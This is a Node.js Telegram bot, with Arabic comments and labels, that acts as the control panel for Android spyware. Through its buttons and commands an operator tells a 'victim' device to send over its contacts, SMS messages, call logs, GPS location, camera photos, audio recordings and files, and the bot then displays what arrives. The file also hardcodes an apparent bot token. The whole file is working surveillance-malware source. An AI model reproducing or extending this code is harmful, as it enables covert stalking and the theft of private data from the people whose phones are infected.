const { Telegraf } = require('telegraf');
const fs = require('fs');

// ⚠️ ضع توكن البوت هنا من BotFather
const BOT_TOKEN = '5826969870:AAF2RAg49eZHLJ62onDtVjBskxgYFvfdkpQ';
const bot = new Telegraf(BOT_TOKEN);

// تخزين معرفات الدردشات
const admins = new Set();
let victimData = {};
let victimChatId = null;

// الأزرار الرئيسية
const mainKeyboard = {
    reply_markup: {
        keyboard: [
            [{ text: '👥 جهات الاتصال' }, { text: '💬 الرسائل النصية' }],
            [{ text: '📞 سجل المكالمات' }, { text: '📍 الموقع' }],
            [{ text: '📸 كاميرا خلفية' }, { text: '🤳 كاميرا أمامية' }],
            [{ text: '🎤 تسجيل صوت' }, { text: '📂 الملفات' }],
            [{ text: '🖼️ كل الصور' }, { text: '📋 لوحة التحكم' }]
        ],
        resize_keyboard: true
    }
};

// عند بدء البوت
bot.start((ctx) => {
    admins.add(ctx.chat.id);
    victimChatId = ctx.chat.id;
    ctx.reply(
        '✅ *تم تفعيل البوت بنجاح*\n\n' +
        'استخدم الأزرار للتحكم بالجهاز\n' +
        'أو أرسل الأوامر يدوياً:\n' +
        '/contacts - جهات الاتصال\n' +
        '/sms - الرسائل\n' +
        '/calls - سجل المكالمات\n' +
        '/location - الموقع\n' +
        '/camera - كاميرا خلفية\n' +
        '/camera_front - كاميرا أمامية\n' +
        '/record - تسجيل صوت (10 ثوان)\n' +
        '/files - الملفات\n' +
        '/images - كل الصور',
        { 
            parse_mode: 'Markdown',
            reply_markup: mainKeyboard.reply_markup 
        }
    );
});

// استقبال البيانات من التطبيق (Webhook)
bot.on('text', (ctx) => {
    const text = ctx.message.text;
    
    // تحقق إذا كان الأمر من التطبيق (JSON)
    if (text.startsWith('{')) {
        try {
            const data = JSON.parse(text);
            handleVictimData(ctx, data);
        } catch (e) {
            // ليس JSON، تجاهل
        }
    }
});

// معالجة الأزرار
bot.hears('👥 جهات الاتصال', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب جهات الاتصال...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'contacts' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('💬 الرسائل النصية', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب الرسائل...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'sms' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('📞 سجل المكالمات', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب سجل المكالمات...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'call_logs' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('📍 الموقع', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب الموقع...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'location' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('📸 كاميرا خلفية', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📸 جاري التقاط صورة...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'camera', camera_id: '0' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('🤳 كاميرا أمامية', async (ctx) => {
    if (victimChatId) {
        ctx.reply('🤳 جاري التقاط صورة بالأمامية...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'camera', camera_id: '1' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('🎤 تسجيل صوت', async (ctx) => {
    if (victimChatId) {
        ctx.reply('🎤 جاري التسجيل لمدة 10 ثوان...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'record_audio', duration: '10' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('📂 الملفات', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب الملفات...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'list_files', path: '' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('🖼️ كل الصور', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب كل الصور...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'get_all_images' }));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز متصل');
    }
});

bot.hears('📋 لوحة التحكم', (ctx) => {
    ctx.reply(
        '📋 *لوحة التحكم*\n\n' +
        'حالة الجهاز: 🟢 متصل\n' +
        'عدد جهات الاتصال: ' + (victimData.contacts ? victimData.contacts.length : 0) + '\n' +
        'عدد الرسائل: ' + (victimData.sms ? victimData.sms.length : 0) + '\n' +
        'عدد المكالمات: ' + (victimData.calls ? victimData.calls.length : 0),
        { parse_mode: 'Markdown' }
    );
});

// الأوامر النصية
bot.command('contacts', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب جهات الاتصال...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'contacts' }));
    }
});

bot.command('sms', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب الرسائل...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'sms' }));
    }
});

bot.command('calls', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب سجل المكالمات...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'call_logs' }));
    }
});

bot.command('location', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📤 جاري سحب الموقع...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'location' }));
    }
});

bot.command('camera', async (ctx) => {
    if (victimChatId) {
        ctx.reply('📸 جاري التقاط صورة...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'camera', camera_id: '0' }));
    }
});

bot.command('camera_front', async (ctx) => {
    if (victimChatId) {
        ctx.reply('🤳 جاري التقاط صورة...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'camera', camera_id: '1' }));
    }
});

bot.command('record', async (ctx) => {
    if (victimChatId) {
        ctx.reply('🎤 جاري التسجيل لمدة 10 ثوان...');
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'record_audio', duration: '10' }));
    }
});

// معالجة البيانات القادمة من الجهاز
function handleVictimData(ctx, data) {
    const type = data.type;
    
    if (type === 'contacts' && data.data) {
        victimData.contacts = data.data;
        let msg = `👥 *جهات الاتصال*\n\n`;
        data.data.slice(0, 20).forEach((c, i) => {
            msg += `${i + 1}. *${c.name || 'مجهول'}* - \`${c.number || ''}\`\n`;
        });
        if (data.data.length > 20) msg += `\n... و${data.data.length - 20} آخرون`;
        ctx.reply(msg, { parse_mode: 'Markdown' });
    }
    
    else if (type === 'sms' && data.data) {
        victimData.sms = data.data;
        let msg = `💬 *آخر الرسائل*\n\n`;
        data.data.slice(0, 10).forEach((s, i) => {
            const typeIcon = s.type === 'inbox' ? '📩' : '📨';
            msg += `${typeIcon} *${s.address || 'مجهول'}*\n\`${s.body || ''}\`\n━━━━━━━━━━━━━\n`;
        });
        if (data.data.length > 10) msg += `\n... و${data.data.length - 10} رسائل أخرى`;
        ctx.reply(msg, { parse_mode: 'Markdown' });
    }
    
    else if (type === 'camera_capture' && data.data) {
        const imageBuffer = Buffer.from(data.data, 'base64');
        ctx.replyWithPhoto({ source: imageBuffer }, { caption: '📸 صورة من الكاميرا' });
    }
    
    else if (type === 'location' && data.data) {
        const loc = data.data;
        if (loc.lat && loc.lon) {
            ctx.replyWithLocation(loc.lat, loc.lon);
            ctx.reply(`📍 *الموقع*\n\nخط العرض: \`${loc.lat}\`\nخط الطول: \`${loc.lon}\`\nالدقة: ${loc.accuracy || '?'} متر\nالمصدر: ${loc.provider || 'GPS'}`, { parse_mode: 'Markdown' });
        }
    }
    
    else if (type === 'call_logs' && data.data) {
        victimData.calls = data.data;
        let msg = `📞 *سجل المكالمات*\n\n`;
        data.data.slice(0, 15).forEach((c, i) => {
            const icon = c.type === 'incoming' ? '📲' : c.type === 'outgoing' ? '📞' : '❌';
            msg += `${icon} *${c.name || c.number || 'مجهول'}* (${c.duration || '0s'})\n`;
        });
        ctx.reply(msg, { parse_mode: 'Markdown' });
    }
    
    else if (type === 'audio_recording' && data.data) {
        const audioBuffer = Buffer.from(data.data, 'base64');
        ctx.replyWithAudio({ source: audioBuffer }, { caption: '🎤 تسجيل صوتي', title: 'Recording' });
    }
    
    else if (type === 'file_manager' && data.data) {
        let msg = `📂 *الملفات* (${data.data.length} عنصر)\n\n`;
        data.data.slice(0, 20).forEach((f, i) => {
            const icon = f.isDir ? '📁' : '📄';
            msg += `${icon} ${f.name}\n`;
        });
        ctx.reply(msg, { parse_mode: 'Markdown' });
        
        // أرسل الأزرار للتصفح
        if (data.data.length > 0) {
            const buttons = data.data.slice(0, 6).map(f => {
                return [{ text: `${f.isDir ? '📁' : '📄'} ${f.name}`, callback_data: `file_${f.path}` }];
            });
            ctx.reply('اختر ملفاً أو مجلداً:', {
                reply_markup: { inline_keyboard: buttons }
            });
        }
    }
    
    else if (type === 'file_download' && data.data) {
        const fileBuffer = Buffer.from(data.data, 'base64');
        ctx.replyWithDocument({ source: fileBuffer, filename: data.name || 'file' });
    }
    
    else if (type === 'error') {
        ctx.reply(`❌ خطأ: ${data.data}`);
    }
    
    else if (type === 'device_info') {
        ctx.reply(
            `🟢 *جهاز متصل*\n\n` +
            `الجهاز: ${data.model || 'Unknown'}\n` +
            `Android: ${data.androidVersion || '?'}\n` +
            `البطارية: ${data.battery || '?'}%\n` +
            `الشبكة: ${data.network || '?'}`,
            { parse_mode: 'Markdown' }
        );
    }
}

// معالجة أزرار الملفات
bot.action(/file_(.+)/, async (ctx) => {
    const path = ctx.match[1];
    if (victimChatId) {
        // هل هو مجلد أم ملف؟
        // نفترض ملف أولاً، وإذا مجلد سنرسل أمر list_files
        ctx.reply(`📥 جاري تحميل: ${path}`);
        bot.telegram.sendMessage(victimChatId, JSON.stringify({ command: 'download_file', path: path }));
    }
});

// تشغيل البوت
bot.launch().then(() => {
    console.log('🤖 Bot is running...');
    console.log(`📱 Bot Username: @${bot.botInfo.username}`);
});

// Graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
